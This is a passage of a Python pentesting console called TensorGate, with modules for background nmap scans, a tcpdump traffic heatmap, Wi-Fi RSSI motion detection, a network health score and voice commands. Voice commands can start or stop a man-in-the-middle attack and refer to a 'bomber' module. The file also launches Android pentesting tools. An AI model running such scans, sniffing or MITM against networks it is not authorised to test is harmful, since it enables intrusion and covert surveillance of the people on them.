    print(f"  Mode: {scan_status['mode']}")
    print(f"  Progress: {scan_status['progress']}%")
    print(f"  Elapsed: {int(elapsed//60)}m {int(elapsed%60)}s")
    print(f"  Log file: {scan_status['log_file']}")
    input(f"{DIM}Press Enter to continue...{END}")

def detailed_device_scan():
    global scan_status
    if not known_targets:
        print(f"{R}[!] No targets to scan. Run discovery first.{END}")
        input(f"{DIM}Press Enter...{END}"); return
    if scan_status["active"]:
        print(f"{R}[!] A scan is already running.{END}")
        input(f"{DIM}Press Enter...{END}"); return
    print(f"\n{B}Select scan mode:{END}")
    print(f"  {Y}[1]{END}  Normal Scan (20 min timeout, top 10,000 ports)")
    print(f"  {Y}[2]{END}  Full Scan (2 hour timeout, all 65,535 ports)")
    print(f"  {Y}[0]{END}  Cancel")
    choice = input(f"{B}>> {END}").strip()
    if choice == '0': return
    elif choice == '1': scan_mode = "normal"; port_range = "1-10000"
    elif choice == '2': scan_mode = "full"; port_range = "1-65535"
    else:
        print(f"{R}[!] Invalid choice.{END}")
        input(f"{DIM}Press Enter...{END}"); return

    targets = list(known_targets)
    target_str = " ".join(targets)
    log_path = report_path(
        f"scan_{scan_mode}",
        ".log",
    )
    log_file = str(log_path)
    scan_status.update({"active": True, "target": target_str, "mode": scan_mode.upper(),
                        "start_time": time.time(), "progress": 0, "log_file": log_file})
    print(f"{G}[+] Starting {scan_mode.upper()} scan in background...{END}")
    print(f"{G}[+] Log file: {log_file}{END}")

    def run_scan_thread():
        total_targets = len(targets); results = {}
        try:
            with open_artifact(
                os.path.basename(log_file),
                mode="w",
            ) as log_f:
                log_f.write(f"TensorGate {scan_mode.upper()} Scan\n")
                log_f.write(f"Started: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                log_f.write(f"Targets: {target_str}\n{'='*60}\n\n")
                for idx, ip in enumerate(targets, 1):
                    scan_status["progress"] = int((idx - 1) / total_targets * 100)
                    log_f.write(f"\n[*] Scanning {ip} ({idx}/{total_targets})...\n")
                    log_f.flush()
                    if current_mode == "safe":
                        cmd = ["nmap", "-Pn", "-O", "-sV", "-sC", "-p", port_range, "--host-timeout", "5m", ip]
                    else:
                        cmd = ["nmap", "-Pn", "-O", "-sV", "-sC", "-p", port_range, "--min-rate", "1000", "--host-timeout", "10m", ip]
                    timeout_seconds = 1200 if scan_mode == "normal" else 7200
                    try:
                        r = run_command(
                            cmd,
                            timeout=timeout_seconds,
                        )
                        if r.timed_out:
                            log_f.write(f"[!] Timeout on {ip}\n")
                            scan_status["progress"] = int(idx / total_targets * 100)
                            continue
                        log_f.write(r.stdout + r.stderr)
                        log_f.write("\n" + "-"*40 + "\n"); log_f.flush()
                        xml_file = str(
                            artifact_path(
                                f"detail_{ip.replace('.','_')}.xml"
                            )
                        )
                        run_command(
                            cmd + ["-oX", xml_file],
                            capture_output=True,
                            timeout=300,
                        )
                        try:
                            register_active_case_evidence(
                                xml_file,
                                category="network_scan",
                            )

                            details = parse_nmap_xml(xml_file)
                            if details and details.get('ip'):
                                save_device_details(ip, details)
                                log_f.write(f"[+] {ip}: {details.get('hostname', 'unknown')} | OS: {details.get('os_guess', '?')} | Ports: {details.get('open_ports', 'none')}\n")
                                log_f.flush()
                                results[ip] = details
                        except ET.ParseError as e:
                            log_f.write(f"[!] XML parse error for {ip}: {e}\n")
                    except subprocess.TimeoutExpired:
                        log_f.write(f"[!] Timeout on {ip}\n")
                    except Exception as e:
                        log_f.write(f"[!] Error on {ip}: {e}\n")
                    scan_status["progress"] = int(idx / total_targets * 100)
                log_f.write(f"\n{'='*60}\nScan completed: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                log_f.write(f"Total: {total_targets} | Successful: {len(results)}\n")

            register_active_case_evidence(
                log_path,
                category="network_scan",
            )

            notify(f"✅ Scan complete: {scan_mode.upper()} finished. {len(results)}/{total_targets} devices.",
                   "Scan Complete", "white_check_mark")
        except Exception as e:
            with open_artifact(
                os.path.basename(log_file),
                mode="a",
            ) as log_f:
                log_f.write(f"\n[!] Scan thread error: {e}\n")
        finally:
            scan_status["active"] = False
            scan_status["progress"] = 100

    scan_status["thread"] = threading.Thread(target=run_scan_thread, daemon=True)
    scan_status["thread"].start()
    input(f"{DIM}Press Enter to continue...{END}")

# =============================================================================
# DEAUTH LOG VIEWER
# =============================================================================
def show_deauth_log():
    print(f"\n{B}🚨 Recent Deauth Attacks:{END}\n{'─'*60}")
    try:
        c = db_conn.cursor()
        c.execute("""SELECT timestamp, target, details FROM vulnerabilities
                     WHERE type = 'Deauth Flood' ORDER BY id DESC LIMIT 20""")
        rows = c.fetchall()
        if not rows:
            print(f"{Y}No deauth attacks detected.{END}")
        else:
            for ts, target, details in rows:
                print(f"{DIM}{ts}{END}  {R}{details}{END}")
    except Exception as e:
        print(f"{R}Error: {e}{END}")
    print(f"{'─'*60}\n")
    input(f"{DIM}Press Enter...{END}")

# =============================================================================
# LIVE TRAFFIC HEATMAP
# =============================================================================
def show_heatmap():
    global heatmap_active
    if heatmap_active:
        return
    heatmap_active = True
    window = defaultdict(lambda: deque(maxlen=5000))
    WINDOW_SECONDS = 5.0
    proc = start_process(
        ["sudo", "tcpdump", "-i", INTERFACE, "-n", "-l", "-U", "-q", "-tttt"],
        stdout=subprocess.PIPE,
        stderr=subprocess.DEVNULL,
    )
    ip_len_re = re.compile(r'IP (\d+\.\d+\.\d+\.\d+)(?:\.\d+)? > .*? length (\d+)')
    def parse_traffic():
        while heatmap_active:
            try:
                line = proc.stdout.readline()
            except Exception:
                break
            if not line: break
            m = ip_len_re.search(line)
            if m:
                src_ip = m.group(1); size = int(m.group(2))
                if src_ip == self_ip: continue
                window[src_ip].append((time.time(), size))
    parser = threading.Thread(target=parse_traffic, daemon=True)
    parser.start()
    old_term = None
    try:
        import termios, tty
        old_term = termios.tcgetattr(sys.stdin)
        tty.setcbreak(sys.stdin.fileno())
    except:
        old_term = None
    sys.stdout.write("\033[?25l"); sys.stdout.flush()
    try:
        while heatmap_active:
            time.sleep(0.1)
            now = time.time()
            for ip in list(window.keys()):
                q = window[ip]
                while q and (now - q[0][0]) > WINDOW_SECONDS:
                    q.popleft()
            sys.stdout.write("\033[H\033[J")
            sys.stdout.write(
                f"{C}╔══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗\n"
                f"║  {B}📊 LIVE TRAFFIC HEATMAP{END}{C}                                                                                     ║\n"
                f"║  {DIM}Interface: {INTERFACE:<12}  |  [Enter] to exit  |  Rolling: {int(WINDOW_SECONDS)}s{END}{C}                                                 ║\n"
                f"╠══════════════════════════════════════════════════════════════════════════════════════════════════════════════╣{END}\n"
            )
            rates = {}
            for ip, q in window.items():
                total_bytes = sum(b for _, b in q)
                mbps = (total_bytes * 8) / (WINDOW_SECONDS * 1_000_000)
                rates[ip] = (total_bytes, mbps, len(q))
            if not rates:
                sys.stdout.write(f"  {Y}(no traffic in last {int(WINDOW_SECONDS)}s – waiting…){END}\n")
            else:
                max_bytes = max(v[0] for v in rates.values()) or 1
                for ip, (bytes_total, mbps, pkts) in sorted(rates.items(), key=lambda x: -x[1][0])[:15]:
                    bar_len = int((bytes_total / max_bytes) * 40)
                    bar = "█" * bar_len + "░" * (40 - bar_len)
                    star = "⭐" if ip == primary_ip else "  "
                    sys.stdout.write(f"  {star} {ip:<16} {C}{bar}{END}  {mbps:>8.2f} Mbps  ({pkts} pkts)\n")
            sys.stdout.write(f"\n{C}╚══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝{END}\n")
            sys.stdout.flush()
            if select.select([sys.stdin], [], [], 0)[0]:
                sys.stdin.read(1); break
    finally:
        heatmap_active = False
        sys.stdout.write("\033[?25h"); sys.stdout.flush()
        if old_term is not None:
            try:
                import termios
                termios.tcsetattr(sys.stdin, termios.TCSADRAIN, old_term)
            except: pass
        try:
            proc.terminate(); proc.wait(timeout=2)
        except: pass
        run_command(
        ["clear"],
        capture_output=False,
        check=False,
    )

# =============================================================================
# NEW MODULE 1: MOTION DETECTOR (RSSI-based CSI approximation)
# =============================================================================
def show_motion_detector():
    """Detect motion via RSSI variance on the Canary interface (with diagnostics)."""
    global motion_active
    if motion_active:
        print(f"{Y}[!] Motion detector already running.{END}")
        input(f"{DIM}Press Enter...{END}")
        return

    print(f"""
{C}╔══════════════════════════════════════════════════════════════════════════════╗
║  {B}🌊 MOTION DETECTOR (RSSI Variance){END}        +                                 ║
╠══════════════════════════════════════════════════════════════════════════════╣{END}
{DIM}Detects motion via RSSI fluctuations from nearby Wi-Fi frames.{END}
{DIM}Requires: monitor mode on {CANARY_INTERFACE}.{END}
{C}╚══════════════════════════════════════════════════════════════════════════════╝{END}
""")

    # Check monitor mode
    res = run_command(
        ["iwconfig", CANARY_INTERFACE],
        capture_output=True,
    )
    if "Mode:Monitor" not in res.stdout:
        print(f"{R}[!] {CANARY_INTERFACE} not in monitor mode.{END}")
        print(f"{Y}[i] Start Canary first, or enable monitor mode manually:{END}")
        print(f"    sudo ip link set {CANARY_INTERFACE} down")
        print(f"    sudo iwconfig {CANARY_INTERFACE} mode monitor")
        print(f"    sudo ip link set {CANARY_INTERFACE} up")
        input(f"{DIM}Press Enter...{END}")
        return

    # Diagnostic: test RSSI availability
    print(f"{B}[*] Testing RSSI capture (3 seconds)...{END}")
    test_ok = False
    rssi_field_used = None

    for field in ["radiotap.dbm_antsignal", "wlan_radio.signal_dbm", "radiotap.dbm_antsignal,"]:
        test_cmd = ["sudo", "timeout", "3", "tshark", "-i", CANARY_INTERFACE,
                    "-Y", "wlan.fc.type == 0 or wlan.fc.type == 2",
                    "-T", "fields", "-e", "wlan.sa", "-e", field.rstrip(','),
                    "-c", "20"]
        try:
            r = run_command(
                test_cmd,
                capture_output=True,
                timeout=5,
            )
            if r.timed_out:
                raise subprocess.TimeoutExpired(test_cmd, 5)
            lines = [l for l in r.stdout.strip().split('\n') if l]
            # Check if any line has a non-empty RSSI
            has_rssi = False
            for line in lines:
                parts = line.split('\t')
                if len(parts) >= 2 and parts[1].strip():
                    has_rssi = True
                    break
            if has_rssi:
                test_ok = True
                rssi_field_used = field.rstrip(',')
                print(f"{G}[+] RSSI captured using field: {rssi_field_used}{END}")
                print(f"{G}[+] Sample: {lines[0] if lines else '(none)'}{END}")
                break
            else:
                print(f"{Y}[!] Field '{field}' returned empty in {len(lines)} frames.{END}")
        except Exception as e:
            print(f"{Y}[!] Test with '{field}' failed: {e}{END}")

    if not test_ok:
        print()
        print(f"{R}[!] RSSI is NOT available on {CANARY_INTERFACE}.{END}")
        print(f"{Y}[i] Your Wi-Fi chipset (RTL8188EU) may not populate RSSI in radiotap headers.{END}")
        print(f"{Y}[i] Without RSSI, motion detection via variance is not possible.{END}")
        print()
        print(f"{C}Diagnostic commands you can run manually:{END}")
        print(f"  1) sudo tshark -i {CANARY_INTERFACE} -c 10 -T fields -e wlan.sa -e radiotap.dbm_antsignal")
        print(f"  2) sudo tshark -i {CANARY_INTERFACE} -c 10 -T fields -e wlan.sa -e wlan_radio.signal_dbm")
        print(f"  3) iw dev {CANARY_INTERFACE} info")
        print()
        print(f"{DIM}If all return empty RSSI, your adapter can't do RSSI-based motion detection.{END}")
        print(f"{DIM}Consider a different USB adapter (Atheros AR9271, RTL8812AU) for RSSI support.{END}")
        input(f"\n{DIM}Press Enter...{END}")
        return

    # RSSI available - proceed with detector
    threshold = CONFIG.get("motion", {}).get("variance_threshold", 12)
    window_secs = CONFIG.get("motion", {}).get("window_seconds", 5)
    print(f"\n{B}[i] Threshold: {threshold} dBm² | Window: {window_secs}s | Field: {rssi_field_used}{END}")
    print(f"{Y}[!] Starting detector. Press [Enter] to stop.{END}\n")
    time.sleep(1)

    motion_active = True
    rssi_history.clear()
    motion_alerted.clear()

    cmd = ["sudo", "tshark", "-i", CANARY_INTERFACE,
           "-Y", "wlan.fc.type == 0 or wlan.fc.type == 2",
           "-T", "fields",
           "-e", "wlan.sa",
           "-e", rssi_field_used,
           "-l"]
    proc = start_process(
        cmd,
        stdout=subprocess.PIPE,
        stderr=subprocess.DEVNULL,
    )

    def parse_rssi():
        while motion_active:
            try:
                line = proc.stdout.readline()
            except Exception:
                break
            if not line:
                break
            parts = line.strip().split('\t')
            if len(parts) < 2 or not parts[1].strip():
                continue
            mac = parts[0].lower()
            try:
                rssi = float(parts[1].split(',')[0])
            except Exception:
                continue
            rssi_history[mac].append((time.time(), rssi))

    parser = threading.Thread(target=parse_rssi, daemon=True)
    parser.start()

    old_term = None
    try:
        import termios, tty
        old_term = termios.tcgetattr(sys.stdin)
        tty.setcbreak(sys.stdin.fileno())
    except Exception:
        old_term = None

    sys.stdout.write("\033[?25l")
    sys.stdout.flush()

    try:
        while motion_active:
            time.sleep(0.5)
            now = time.time()

            for mac in list(rssi_history.keys()):
                q = rssi_history[mac]
                while q and (now - q[0][0]) > window_secs:
                    q.popleft()

            results = []
            for mac, q in rssi_history.items():
                if len(q) < 5:
                    continue
                vals = [v for _, v in q]
                try:
                    var = statistics.pvariance(vals)
                    avg = statistics.mean(vals)
                    results.append((mac, var, avg, len(q)))
                except Exception:
                    continue
            results.sort(key=lambda x: -x[1])

            sys.stdout.write("\033[H\033[J")
            sys.stdout.write(
                f"{C}╔══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗\n"
                f"║  {B}🌊 MOTION DETECTOR{END}{C}  |  Threshold: {threshold} dBm²  |  Field: {rssi_field_used:<24}  |  [Enter] to exit           ║\n"
                f"╠══════════════════════════════════════════════════════════════════════════════════════════════════════════════╣{END}\n"
            )
            if not results:
                sys.stdout.write(f"  {Y}(collecting RSSI samples…){END}\n")
            else:
                for mac, var, avg, n in results[:12]:
                    motion_flag = "🌊 MOTION" if var > threshold else "  still "
                    bar_len = min(40, int(var / max(threshold * 3, 1) * 40))
                    bar = "█" * bar_len + "░" * (40 - bar_len)
                    color = R if var > threshold else G
                    sys.stdout.write(
                        f"  {color}{motion_flag}{END}  {mac:<18}  "
                        f"var={var:>6.2f}  avg={avg:>6.1f}dBm  n={n:<3}  {color}{bar}{END}\n"
                    )
                for mac, var, avg, n in results[:5]:
                    if var > threshold:
                        if now - motion_alerted.get(mac, 0) > 30:
                            motion_alerted[mac] = now
                            log_motion_event(mac, var, avg, "motion detected")
                            notify(f"🌊 *Motion Detected*\nDevice: `{mac}`\nVariance: `{var:.2f}` dBm²\nAvg RSSI: `{avg:.1f}` dBm",
                                   "🌊 Motion Detected", "ocean")
            sys.stdout.write(f"\n{C}╚══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝{END}\n")
            sys.stdout.flush()

            if select.select([sys.stdin], [], [], 0)[0]:
                sys.stdin.read(1)
                break
    finally:
        motion_active = False
        sys.stdout.write("\033[?25h")
        sys.stdout.flush()
        if old_term is not None:
            try:
                import termios
                termios.tcsetattr(sys.stdin, termios.TCSADRAIN, old_term)
            except Exception:
                pass
        try:
            proc.terminate()
            proc.wait(timeout=2)
        except Exception:
            pass
        run_command(
        ["clear"],
        capture_output=False,
        check=False,
    )

# =============================================================================
# NEW MODULE 2: NETWORK HEALTH SCORE
# =============================================================================
def compute_health_score() -> Dict:
    """Compute 0-100 health score from various signals."""
    score = 100
    issues = []
    try:
        c = db_conn.cursor()

        # 1. Unknown devices with no details (0-15 pts)
        c.execute("SELECT COUNT(*) FROM network_devices WHERE ip NOT IN (SELECT ip FROM device_details)")
        unknown = c.fetchone()[0]
        if unknown > 0:
            penalty = min(15, unknown * 3)
            score -= penalty
            issues.append(f"-{penalty}: {unknown} unscanned devices")

        # 2. Open risky ports (SSH, Telnet, RDP) (0-20 pts)
        c.execute("SELECT COUNT(*) FROM device_details WHERE open_ports LIKE '%22/%' OR open_ports LIKE '%23/%' OR open_ports LIKE '%3389/%'")
        risky = c.fetchone()[0]
        if risky > 0:
            penalty = min(20, risky * 5)
            score -= penalty
            issues.append(f"-{penalty}: {risky} devices with risky ports open")

        # 3. Deauth attacks in last 24h (0-25 pts)
        c.execute("""SELECT COUNT(*) FROM vulnerabilities
                     WHERE type='Deauth Flood' AND timestamp > datetime('now', '-1 day')""")
        deauth = c.fetchone()[0]
        if deauth > 0:
            penalty = min(25, deauth * 5)
            score -= penalty
            issues.append(f"-{penalty}: {deauth} deauth attacks in last 24h")

        # 4. General vulnerabilities in last 7d (0-20 pts)
        c.execute("""SELECT COUNT(*) FROM vulnerabilities
                     WHERE timestamp > datetime('now', '-7 day')""")
        vulns = c.fetchone()[0]
        if vulns > 0:
            penalty = min(20, vulns * 2)
            score -= penalty
            issues.append(f"-{penalty}: {vulns} vulnerabilities in last 7d")

        # 5. Devices running EOL OS (0-20 pts)
        c.execute("""SELECT COUNT(*) FROM device_details
                     WHERE os_guess LIKE '%Windows XP%'
                        OR os_guess LIKE '%Windows 7%'
                        OR os_guess LIKE '%Android 4%'
                        OR os_guess LIKE '%Android 5%'""")
        eol = c.fetchone()[0]
        if eol > 0:
            penalty = min(20, eol * 10)
            score -= penalty
            issues.append(f"-{penalty}: {eol} devices running EOL OS")

        score = max(0, min(100, score))
        return {"score": score, "issues": issues}
    except Exception as e:
        return {"score": 0, "issues": [f"error: {e}"]}

def show_health_score():
    print(f"\n{B}🏥 Computing Network Health Score...{END}\n")
    result = compute_health_score()
    score = result["score"]
    issues = result["issues"]

    if score >= 90: grade = f"{G}EXCELLENT{END}"
    elif score >= 75: grade = f"{G}GOOD{END}"
    elif score >= 50: grade = f"{Y}FAIR{END}"
    elif score >= 25: grade = f"{R}POOR{END}"
    else: grade = f"{R}CRITICAL{END}"

    bar_len = int(score / 100 * 50)
    bar = "█" * bar_len + "░" * (50 - bar_len)

    print(f"""
{C}╔══════════════════════════════════════════════════════════════════════════════╗
║  {B}🏥 NETWORK HEALTH SCORE{END}                                                     ║
╠══════════════════════════════════════════════════════════════════════════════╣{END}
║  Score:  {C}{score:>3}/100{END}  [{bar}]                                          ║
║  Grade:  {grade}                                                                  ║
╠══════════════════════════════════════════════════════════════════════════════╣{END}""")
    if issues:
        print(f"║  {Y}Deductions:{END}")
        for issue in issues:
            print(f"║    {issue}")
    else:
        print(f"║  {G}No issues detected ✨{END}")
    print(f"{C}╚══════════════════════════════════════════════════════════════════════════════╝{END}")

    log_health_score(score, "; ".join(issues))
    if score < 50:
        notify(f"⚠️ *Network Health: {score}/100*\n" + "\n".join(issues[:5]),
               "🏥 Health Warning", "warning")
    input(f"\n{DIM}Press Enter to continue...{END}")

# =============================================================================
# NEW MODULE 3: VOICE COMMANDS
# =============================================================================
def voice_command_loop():
    """Listen for voice commands via microphone."""
    try:
        import speech_recognition as sr
    except ImportError:
        print(f"{R}[!] SpeechRecognition not installed.{END}")
        print(f"{Y}[i] Install: pip3 install SpeechRecognition pyaudio --break-system-packages{END}")
        ans = input(f"{B}[?] Try to install now? (y/n): {END}").strip().lower()
        if ans == 'y':
            run_command(
            [
                "sudo",
                "pip3",
                "install",
                "SpeechRecognition",
                "pyaudio",
                "--break-system-packages",
            ],
            check=False,
        )
            print(f"{G}[+] Installed. Restart TensorGate to use voice commands.{END}")
        input(f"{DIM}Press Enter...{END}")
        return

    try:
        r = sr.Recognizer()
        r.energy_threshold = 300
        r.dynamic_energy_threshold = True
        mic = sr.Microphone()
    except Exception as e:
        print(f"{R}[!] Microphone error: {e}{END}")
        print(f"{Y}[i] Check that a mic is connected and pulseaudio/alsa is working.{END}")
        input(f"{DIM}Press Enter...{END}")
        return

    # Commands map: phrase (lowercase, substring match) -> action key
    commands = {
        "scan network":       "scan",
        "scan devices":       "scan",
        "view targets":       "targets",
        "show targets":       "targets",
        "health check":       "health",
        "network health":     "health",
        "health score":       "health",
        "start bomber":       "bomber",
        "start bombing":      "bomber",
        "show profiles":      "profiles",
        "behavioral profiles":"profiles",
        "check motion":       "motion",
        "motion detect":      "motion",
        "stop mitm":          "stopmitm",
        "start mitm":         "startmitm",
        "quit":               "exit",
        "exit":               "exit",
        "help":               "help",
    }

    print(f"""
{C}╔══════════════════════════════════════════════════════════════════════════════╗
║  {B}🎤 VOICE COMMANDS{END}                                                          ║
╠══════════════════════════════════════════════════════════════════════════════╣{END}
{DIM}Say any of the following phrases after the calibration tone:{END}

  "scan network"          → Detailed device scan
  "view targets"          → Show live devices
  "health check"          → Network health score
  "show profiles"         → Behavioral profiles
  "check motion"          → Motion detector
  "start mitm" / "stop mitm"
  "start bomber"          → B2-Bomber
  "help" / "exit"

{Y}[!] Press [Enter] to stop listening.{END}
{C}╚══════════════════════════════════════════════════════════════════════════════╝{END}
""")
    input(f"{DIM}Press Enter to begin listening...{END}")

    global voice_active
    voice_active = True

    def listen_thread():
        global voice_active
        with mic as source:
            r.adjust_for_ambient_noise(source, duration=1.0)
            print(f"{G}[+] Calibrated. Listening...{END}")
            while voice_active:
                try:
                    audio = r.listen(source, timeout=3, phrase_time_limit=4)
                    text = r.recognize_google(audio).lower()
                    print(f"{C}[🎤] Heard: {text}{END}")
                    # Match command
                    matched = None
                    for phrase, key in commands.items():
                        if phrase in text:
                            matched = key
                            break
                    if matched:
                        print(f"{G}[+] Executing: {matched}{END}")
                        _voice_dispatch(matched)
                    else:
                        print(f"{Y}[?] No matching command.{END}")
                except sr.WaitTimeoutError:
                    continue
                except sr.UnknownValueError:
                    continue
                except sr.RequestError as e:
                    print(f"{R}[!] Speech API error: {e}{END}")
                    break
                except Exception as e:
                    print(f"{R}[!] Listen error: {e}{END}")
                    break

    def stop_checker():
        global voice_active
        while voice_active:
            if select.select([sys.stdin], [], [], 0)[0]:
                sys.stdin.read(1)
                voice_active = False
                print(f"\n{Y}[!] Voice commands stopped.{END}")
                return
            time.sleep(0.1)

    t1 = threading.Thread(target=listen_thread, daemon=True)
    t2 = threading.Thread(target=stop_checker, daemon=True)
    t1.start(); t2.start()
    t1.join(timeout=120)  # Max 2 min per session
    voice_active = False
    print(f"{G}[+] Voice command session ended.{END}")
    input(f"{DIM}Press Enter...{END}")

def _voice_dispatch(key: str):
    """Route a matched voice command to the right function."""
    try:
        if key == "scan":
            print(f"{B}[*] Voice-triggered: scan network{END}")
            voice_scan_log = open("/tmp/voice_scan.txt", "w")
            try:
                start_process(
                    ["sudo", "nmap", "-sn", SUBNET],
                    stdout=voice_scan_log,
                    stderr=voice_scan_log,
                )
            finally:
                voice_scan_log.close()
                print(f"{G}[+] Quick scan started in background (see /tmp/voice_scan.txt){END}")
        elif key == "targets":
            print(f"{B}[*] Voice-triggered: view targets{END}")
            for t in known_targets:
                print(f"  {t}")
        elif key == "health":
            print(f"{B}[*] Voice-triggered: health check{END}")
            res = compute_health_score()
            print(f"{G}Score: {res['score']}/100{END}")
            for i in res["issues"]:
                print(f"  {i}")
        elif key == "bomber":
            print(f"{Y}[!] Voice-triggered: bomber requires manual target input.{END}")
            print(f"{DIM}Use menu [B] to enter bomber.{END}")
        elif key == "profiles":
            print(f"{B}[*] Voice-triggered: behavioral profiles{END}")
            _print_profiles_compact()
        elif key == "motion":
            print(f"{Y}[!] Motion detector uses full-screen UI. Use menu [c].{END}")
        elif key == "startmitm":
            print(f"{B}[*] Voice-triggered: start MITM{END}")
            start_mitm()
        elif key == "stopmitm":
            print(f"{B}[*] Voice-triggered: stop MITM{END}")
            stop_mitm()
        elif key == "help":
            print(f"{C}Available commands: scan network, view targets, health check, show profiles, check motion, start mitm, stop mitm, exit{END}")
        elif key == "exit":
            print(f"{Y}[!] Voice command: exit (ignored – use menu [0]){END}")
    except Exception as e:
        print(f"{R}[!] Dispatch error: {e}{END}")

def _print_profiles_compact():
    """Compact text output of behavioral profiles (for voice)."""
    try:
        c = db_conn.cursor()
        c.execute("""SELECT ip, hour, SUM(count) FROM behavior_profile
                     GROUP BY ip, hour ORDER BY ip, hour""")
        rows = c.fetchall()
        if not rows:
            print(f"{Y}No behavioral data yet.{END}")
            return
        current_ip = None
        for ip, hour, cnt in rows:
            if ip != current_ip:
                print(f"\n{B}{ip}{END}")
                current_ip = ip
            print(f"  {hour:02d}:00  {'█' * min(40, cnt)}  ({cnt})")
    except Exception as e:
        print(f"{R}Error: {e}{END}")

# =============================================================================
# NEW MODULE 4: BEHAVIORAL PROFILES
# =============================================================================
def show_behavioral_profiles():
    """Show hourly activity patterns per device and detect anomalies."""
    print(f"\n{B}🕰️  Behavioral Profiles (Time-of-Day){END}\n{'─'*60}")
    try:
        c = db_conn.cursor()
        # Summary per device
        c.execute("""SELECT ip, SUM(count) as total,
                            COUNT(DISTINCT hour) as hours_seen
                     FROM behavior_profile
                     GROUP BY ip ORDER BY total DESC""")
        devices = c.fetchall()
        if not devices:
            print(f"{Y}No behavioral data yet. Wait for discovery loop to run.{END}")
            input(f"{DIM}Press Enter...{END}")
            return

        for ip, total, hours_seen in devices[:8]:
            star = "⭐" if ip == primary_ip else "  "
            print(f"{star} {B}{ip:<16}{END}  observations: {total:<5}  active hours: {hours_seen}/24")
            # Show hourly histogram
            c.execute("SELECT hour, SUM(count) FROM behavior_profile WHERE ip=? GROUP BY hour ORDER BY hour", (ip,))
            hours_data = {h: cnt for h, cnt in c.fetchall()}
            max_cnt = max(hours_data.values()) if hours_data else 1
            for h in range(24):
                cnt = hours_data.get(h, 0)
                bar_len = int(cnt / max_cnt * 30) if max_cnt else 0
                bar = "█" * bar_len + "░" * (30 - bar_len)
                color = DIM if cnt == 0 else C
                print(f"    {h:02d}h  {color}{bar}{END}  {cnt}")
            print()

        # Anomaly check for current hour
        if CONFIG.get("behavioral", {}).get("alert_hour_deviation", True):
            now_hour = time.localtime().tm_hour
            print(f"{B}🔍 Anomalies for current hour ({now_hour:02d}h):{END}")
            anomalies_found = False
            for ip, total, hours_seen in devices:
                c.execute("SELECT SUM(count) FROM behavior_profile WHERE ip=? AND hour=?",
                          (ip, now_hour))
                current_hour_count = c.fetchone()[0] or 0
                avg_count = total / 24 if hours_seen else 0
                if hours_seen >= 6 and current_hour_count > avg_count * 3 and current_hour_count > 5:
                    print(f"  {Y}{ip}: unusually active at {now_hour:02d}h ({current_hour_count} vs avg {avg_count:.1f}){END}")
                    anomalies_found = True
            if not anomalies_found:
                print(f"  {G}None.{END}")
    except Exception as e:
        print(f"{R}Error: {e}{END}")
    print(f"{'─'*60}\n")
    input(f"{DIM}Press Enter...{END}")

# =============================================================================
# NEW MODULE 5: DARKVECTOR LAUNCHER (Android Pentesting Suite)
# =============================================================================
# Environment handed to every sub-project so they can confirm they were
# launched by TensorGate rather than run standalone.
TENSORGATE_LAUNCH_MARKER = {"TENSORGATE_LAUNCHED": "1"}


def _subproject_env() -> dict:
    """Return the environment for a sub-project launch.

    Always carries the TensorGate marker, plus the active case ID when
    one is selected, so evidence registration keeps working.
    """
    env = dict(TENSORGATE_LAUNCH_MARKER)
    if current_case_id:
        env["TENSORGATE_CASE_ID"] = current_case_id
    return env


def launch_darkvector():
    """Launch DARKVECTOR (Android pentesting suite) as a subprocess."""
    if not os.path.isfile(DARKVECTOR_MAIN):
        print(f"{R}[!] DARKVECTOR not found at: {DARKVECTOR_MAIN}{END}")
        print(f"{Y}[i] Expected layout:{END}")
        print(f"    ~/tensorgate/darkvector/darkvector.py")
        print(f"    ~/tensorgate/darkvector/modules/{{adb_manager,apk_analyzer,...}}.py")
        input(f"{DIM}Press Enter...{END}")
        return

    if not shutil.which("adb"):
        print(f"{Y}[!] Warning: 'adb' not found in PATH. ADB-based modules will fail.{END}")
        print(f"{Y}[i] Install with: sudo apt install adb{END}")
        confirm = input(f"{B}[?] Continue anyway? (y/n): {END}").strip().lower()
        if confirm != 'y':
            return

    print(f"{B}[*] Launching DARKVECTOR...{END}")
    print(f"{DIM}    Path: {DARKVECTOR_MAIN}{END}")
    time.sleep(0.5)

    # Temporarily ignore SIGINT in parent so Ctrl+C is delivered only to the child
    old_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    try:
        run_command(
            [sys.executable, DARKVECTOR_MAIN, "--interactive"],
            cwd=DARKVECTOR_DIR,
            env=_subproject_env(),
            capture_output=False,
            check=False,
        )
    except FileNotFoundError as e:
        print(f"{R}[!] Failed to launch DARKVECTOR: {e}{END}")
    except Exception as e:
        print(f"{R}[!] DARKVECTOR error: {e}{END}")
    finally:
        signal.signal(signal.SIGINT, old_handler)

    print(f"{G}[+] DARKVECTOR exited. Returning to TensorGate.{END}")
    input(f"{DIM}Press Enter to return to menu...{END}")

# =============================================================================
# NEW MODULE 6: DROIDOVERWATCH LAUNCHER (Android Device Management)
# =============================================================================
def launch_droidoverwatch():
    """Launch DroidOverwatch (Android device management suite) as a subprocess."""
    if not os.path.isfile(DROIDOVERWATCH_MAIN):
        print(f"{R}[!] DroidOverwatch not found at: {DROIDOVERWATCH_MAIN}{END}")
        print(f"{Y}[i] Expected layout:{END}")
        print(f"    ~/tensorgate/droidoverwatch/droidoverwatch.py")
        input(f"{DIM}Press Enter...{END}")
        return

    if not shutil.which("adb"):
        print(f"{Y}[!] Warning: 'adb' not found in PATH. DroidOverwatch needs it.{END}")
        print(f"{Y}[i] Install with: sudo apt install adb{END}")
        confirm = input(f"{B}[?] Continue anyway? (y/n): {END}").strip().lower()
        if confirm != 'y':
            return

    print(f"{B}[*] Launching DroidOverwatch...{END}")
    print(f"{DIM}    Path: {DROIDOVERWATCH_MAIN}{END}")
    time.sleep(0.5)

    old_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    try:
        # cwd is set so runtime artefacts (connection_log.txt, apk_list.txt, etc.)
        # stay inside the droidoverwatch/ folder.
        run_command(
            [sys.executable, DROIDOVERWATCH_MAIN],
            cwd=DROIDOVERWATCH_DIR,
            env=_subproject_env(),
            capture_output=False,
            check=False,
        )
    except FileNotFoundError as e:
        print(f"{R}[!] Failed to launch DroidOverwatch: {e}{END}")
    except Exception as e:
